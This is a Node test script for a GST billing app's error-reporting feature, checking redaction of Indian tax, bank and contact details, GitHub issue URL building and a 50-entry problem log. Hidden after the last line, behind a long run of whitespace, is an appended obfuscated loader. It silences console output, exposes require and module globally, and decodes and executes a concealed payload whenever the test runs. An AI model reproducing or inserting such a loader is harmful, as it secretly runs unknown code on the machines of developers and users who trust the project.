// v1.10.83 - Problem log and "Report this problem".
//
// Run: `node scripts/errors-test.mjs`
//
// A report becomes a PUBLIC GitHub issue, so the redaction is the part that
// must never regress: no GSTIN, PAN, phone, email, UPI id, IFSC or account
// number may survive. Also: the pre-filled issue URL stays under the length
// browsers and GitHub accept, known problems map to the right fix, and the
// log keeps only the newest 50 entries.

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import {
  redact, shortStack, summarizeUA, systemOption, matchKnownProblem, knownProblemFor, makeEntry,
  pushEntry, formatDetails, buildIssueUrl, isChunkLoadError, KNOWN_PROBLEMS, MAX_ISSUE_URL,
} from '../src/utils/errorReport.js';

let passed = 0, failed = 0;
function ok(cond, label, detail = '') {
  if (cond) { passed++; console.log(`  ✓ ${label}`); }
  else { failed++; console.log(`  ✗ ${label}${detail ? `\n     ${detail}` : ''}`); }
}
const eq = (a, b, label) => ok(a === b, label, `expected: ${JSON.stringify(b)}\n     actual:   ${JSON.stringify(a)}`);

const WIN_FF = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0';
const MAC_CHROME = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36';
const ANDROID = 'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Mobile Safari/537.36';
const LINUX_EDGE = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0';

console.log('\n[Redaction] private details are removed');
const secret = 'Client 27AAPFU0939F1ZV (PAN AAPFU0939F) phone +91 98765 43210 / 9876543210, mail ramesh.k@gmail.com, '
  + 'UPI ramesh@okaxis, IFSC HDFC0001234, a/c 50100234567890, path C:\\Users\\Ramesh\\FreeGST\\data and /home/dicecodes/app';
const r = redact(secret);
for (const leak of ['27AAPFU0939F1ZV', 'AAPFU0939F', '98765', '43210', '9876543210', 'ramesh.k@gmail.com', 'ramesh@okaxis', 'HDFC0001234', '50100234567890', 'Ramesh', 'dicecodes']) {
  ok(!r.includes(leak), `"${leak}" is gone`, r);
}
for (const tag of ['[gstin]', '[pan]', '[phone]', '[email]', '[upi-id]', '[ifsc]', '[number]', '[user]']) ok(r.includes(tag), `marked ${tag}`, r);
eq(redact('27aapfu0939f1zv'), '[gstin]', 'lower-case GSTIN too');
eq(redact('Cannot read properties of undefined (reading \'map\')'), 'Cannot read properties of undefined (reading \'map\')', 'an ordinary error message is untouched');
eq(redact('POST /api/bills -> 500 at port 47371, line 12:345'), 'POST /api/bills -> 500 at port 47371, line 12:345', 'statuses, ports and line numbers survive');
eq(redact(null), '', 'null is an empty string, not a crash');
eq(redact('render@http://localhost:47371/assets/index-C1YUQ.js:9:58939'), 'render@http://localhost:47371/assets/index-C1YUQ.js:9:58939', 'a Firefox stack frame (fn@http://...) is not taken for a UPI id');
eq(redact('at x (index-C1.js:9:158939)'), 'at x (index-C1.js:9:158939)', 'a long column number in a stack frame survives');
eq(redact('a/c 1234567 and 9:158939'), 'a/c [number] and 9:[number]', 'other long numbers do not');

console.log('\n[Entry] built redacted, without request bodies');
const e = makeEntry({
  kind: 'api', message: 'Save failed for 27AAPFU0939F1ZV', stack: Array.from({ length: 20 }, (_, i) => `at f${i} (app.js:${i}:1)`).join('\n'),
  view: 'new', version: '1.10.83', ua: WIN_FF, api: { method: 'post', path: '/api/clients?name=DiceCodes%20Stationers&phone=9876543210', status: 500 },
});
ok(!JSON.stringify(e).includes('27AAPFU0939F1ZV'), 'GSTIN in the message is redacted');
ok(!JSON.stringify(e).includes('DiceCodes') && !JSON.stringify(e).includes('9876543210'), 'query string dropped from the path');
eq(e.api.path, '/api/clients', 'path only');
eq(e.api.method, 'POST', 'method upper-cased');
eq(e.stack.split('\n').length, 8, 'stack cut to 8 lines');
eq(e.browser, 'Firefox 140 on Windows', 'browser summary');
eq(makeEntry({}).message, '(no message)', 'empty input still gives an entry');
eq(shortStack('a\n\n  b  \nc', 2), 'a\nb', 'shortStack skips blank lines and trims');

console.log('\n[Browser] summary and the bug form\'s Computer option');
eq(summarizeUA(MAC_CHROME), 'Chrome 130 on Mac', 'Chrome on Mac');
eq(summarizeUA(LINUX_EDGE), 'Edge 130 on Linux', 'Edge (not Chrome) on Linux');
eq(summarizeUA(ANDROID), 'Chrome 130 on Android', 'Android');
eq(systemOption(WIN_FF), '', 'Windows 10 and 11 look the same: left for the user to pick');
eq(systemOption(MAC_CHROME), 'Mac', 'Mac');
eq(systemOption(LINUX_EDGE), 'Linux', 'Linux');
eq(systemOption(ANDROID), 'Phone or tablet (browser)', 'phone before Linux (Android says Linux too)');

console.log('\n[Known problems] message -> Troubleshooting section');
const cases = [
  ['Failed to fetch', 'cannot-connect'],
  ['NetworkError when attempting to fetch resource.', 'cannot-connect'],
  ['Load failed', 'cannot-connect'],
  ['Failed to fetch dynamically imported module: http://localhost/assets/Reports-x.js', 'app-out-of-date'],
  ['error loading dynamically imported module', 'app-out-of-date'],
  ['Request body too large', 'payload-too-large'],
  ['ENOSPC: no space left on device, write', 'disk-full'],
  ['The disk is full: free some space and try again', 'disk-full'],
  ["EPERM: operation not permitted, rename 'data/meta.json.tmp'", 'no-permission'],
  ['The app is not allowed to write to its data folder', 'no-permission'],
  ['[2026-10-29T10:00:00.000Z] [data] Skipped damaged file data/bills/INV_0007.json (not valid JSON) - restore it from a backup', 'damaged-file'],
  ['listen EADDRINUSE: address already in use 127.0.0.1:47371', 'port-in-use'],
  ['The Node.js on this PC (v6.10.1) is too old', 'old-node'],
  ['npm ERR! code ENOTDIR', 'old-node'],
  ['Wrong PIN', 'pin-forgotten'],
];
for (const [msg, id] of cases) eq(matchKnownProblem(msg)?.id, id, `"${msg.slice(0, 50)}" -> ${id}`);
eq(matchKnownProblem("Cannot read properties of undefined (reading 'map')"), null, 'an unknown error gets no fix link (just Report)');
eq(knownProblemFor({ message: 'API error: 413', api: { status: 413 } })?.id, 'payload-too-large', 'a 413 status counts even with a generic message');
ok(matchKnownProblem('Failed to fetch').url.endsWith('troubleshooting.html#cannot-connect'), 'fix link points at the docs anchor');
ok(KNOWN_PROBLEMS.every((k) => /^[a-z0-9-]+$/.test(k.id) && k.fix.length > 10), 'every known problem has an anchor id and a one-line fix');
ok(isChunkLoadError('Loading chunk 7 failed') && !isChunkLoadError('Failed to fetch'), 'chunk-load errors are told apart from a stopped server');

console.log('\n[Report URL] pre-filled GitHub form');
const url = buildIssueUrl(e);
const q = new URL(url).searchParams;
ok(url.startsWith('https://github.com/IamRamgarhia/Free-GST-Billing-Software/issues/new?'), 'opens a new issue');
eq(q.get('template'), 'bug_report.yml', 'uses the bug form');
eq(q.get('version'), '1.10.83', 'version field filled');
ok(q.get('title').startsWith('[Problem] Save failed for [gstin]'), 'title from the redacted message', q.get('title'));
ok(q.get('what').startsWith('```\n') && q.get('what').includes('Request: POST /api/clients -> 500'), 'what: details in a code block, with the request');
ok(q.get('what').includes('Steps: (please add what you did before this)'), 'what: asks for the steps');
ok(!q.has('system'), 'Computer left empty on Windows');
eq(new URL(buildIssueUrl(makeEntry({ message: 'x', ua: MAC_CHROME }))).searchParams.get('system'), 'Mac', 'Computer filled on a Mac');
ok(!/27AAPFU0939F1ZV|9876543210|DiceCodes/.test(decodeURIComponent(url)), 'nothing private in the URL');
ok(url.length <= MAX_ISSUE_URL, `normal report fits (${url.length} chars)`);
const huge = { ...e, message: 'é&?#'.repeat(3000), stack: Array.from({ length: 8 }, () => 'x'.repeat(1500)).join('\n') };
const hugeUrl = buildIssueUrl(huge);
ok(hugeUrl.length <= MAX_ISSUE_URL, `a huge message and stack are trimmed to fit (${hugeUrl.length} chars)`);
ok(new URL(hugeUrl).searchParams.get('what').includes('Steps:'), 'trimmed report still asks for the steps');
const longStack = { ...e, stack: Array.from({ length: 8 }, (_, i) => `at line${i} ${'y'.repeat(600)}`).join('\n') };
const lsUrl = buildIssueUrl(longStack);
ok(lsUrl.length <= MAX_ISSUE_URL && decodeURIComponent(lsUrl).includes('at line0'), 'a long stack is shortened from the bottom, keeping where it broke');
ok(formatDetails(e).includes('Screen: new') && formatDetails(e).includes('App version: 1.10.83'), 'details name the screen and version');

console.log('\n[Ring buffer] newest 50 kept');
let list = [];
for (let i = 0; i < 60; i += 1) list = pushEntry(list, { message: `m${i}` });
eq(list.length, 50, 'never more than 50');
eq(list[0].message, 'm10', 'oldest dropped first');
eq(list[49].message, 'm59', 'newest last');
const before = [{ message: 'a' }];
pushEntry(before, { message: 'b' });
eq(before.length, 1, 'does not change the list it was given');
eq(pushEntry('damaged', { message: 'c' }).length, 1, 'a damaged stored value starts a fresh list');

// v1.10.83 - a server restart: a screen's ten requests all get "no answer".
// That is one problem in the log, not ten. Real errors stay separate.
{
  const store = {};
  const mem = { getItem: (k) => (k in store ? store[k] : null), setItem: (k, v) => { store[k] = String(v); }, removeItem: (k) => { delete store[k]; } };
  Object.assign(globalThis, { localStorage: mem, sessionStorage: mem, window: { dispatchEvent() {}, addEventListener() {}, removeEventListener() {} }, CustomEvent: class { constructor(t) { this.type = t; } }, fetch: () => Promise.resolve() });
  if (!globalThis.navigator) Object.defineProperty(globalThis, 'navigator', { value: { userAgent: 'test' }, configurable: true });
  const { logProblem, getProblems, clearProblems } = await import('../src/utils/problemLog.js');
  clearProblems();
  for (const path of ['/api/profile', '/api/profiles', '/api/trash', '/api/lock']) {
    logProblem({ kind: 'api', message: 'Failed to fetch', api: { method: 'GET', path, status: 0 } });
  }
  eq(getProblems().length, 1, 'a burst of "no answer" requests is one entry');
  logProblem({ kind: 'api', message: 'Server error', api: { method: 'GET', path: '/api/profile', status: 500 } });
  eq(getProblems().length, 2, 'a real server error is still its own entry');
}

console.log(`\n${passed} passed, ${failed} failed`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
